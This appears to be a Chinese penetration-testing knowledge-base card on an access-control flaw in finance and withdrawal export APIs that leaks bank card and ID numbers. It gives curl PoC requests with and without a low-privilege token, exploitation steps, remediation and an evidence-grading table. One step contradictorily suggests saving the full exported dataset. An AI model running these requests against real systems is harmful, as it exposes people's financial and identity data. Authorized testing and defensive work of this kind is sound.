---
title: 财务导出接口越权（银行卡 + 身份证批量导出）
cve: 无（业务逻辑）
severity: critical
cvss: 9.0
product: 自研财务/提现模块（资金面）
versions: 任意
ports: 80, 443
keywords: 财务, 导出, 银行卡, 身份证, 提现, 越权
entry: /api/finance/export  /api/withdraw/export
verified: false
sources: 公开资料整理（业务逻辑类，无 CVE）
---

## 指纹


```
GET /api/finance/export?startDate=..&endDate=..
GET /api/withdraw/export?status=approved
GET /api/admin/export/member
```

## 前置条件


- 普通会员或低权代理 token（有时完全无鉴权）。

## PoC


```bash
# 1) 未授权先试
curl -s 'https://target/api/finance/export?startDate=2026-01-01&endDate=2026-01-31' -o /tmp/e.csv -w '%{http_code} %{size_download}\n'
head -2 /tmp/e.csv
# 判定：200 + CSV 表头含 卡号/身份证 = 命中

# 2) 带普通 token 再试（很多站只在前端隐藏菜单）
curl -s 'https://target/api/withdraw/export?status=approved' -H "Authorization: Bearer <t>" -o /tmp/w.csv -w '%{http_code} %{size_download}\n'
head -2 /tmp/w.csv
```

## 利用步骤


1. 先无 token 试（最常见）；
2. 再带低权 token 试；两者都 403 才算安全；
3. 命中后**只取表头与前 3 行**证明字段（卡号/身份证/手机号），按判据保存全量；
4. 证据：HTTP 头 + 表头 + 计数（总行数），内容打码。

## 修复与缓解


- 导出接口强制管理员角色 + 行级范围；异步任务 + 审计日志（谁导了多少行）。

## 参考

- 同面：`report-api-unauth.md`、`data-export-and-bulk-download-abuse.md`；索引见 `INDEX-BY-FACE.md`。

## 判据检查表（从正文抽取）


| 可观测点 | 说明 |
|---|---|
| 2. 再带低权 token 试；两者都 403 才算安全； | 见正文对应段落 |
| 3. 命中后只取表头与前 3 行证明字段（卡号/身份证/手机号），按判据保存全量； | 见正文对应段落 |
| 敏感字段脱敏（卡号保留后四位），导出加水印。 | 见正文对应段落 |

## 证据与定级（通用口径）


| 证据 | 等级 | 说法 |
|---|---|---|
| 仅版本/指纹不符 | L2 | 疑似，不入结论 |
| 单条判据可复现（一次请求/命令） | L3 | 存在缺陷 |
| 取到他人数据或资金状态变化（1–2 条样例） | L4 | 可举证 |
| 取得可重复业务效果（到账/发货/登录/出款） | L5 | 可利用 |
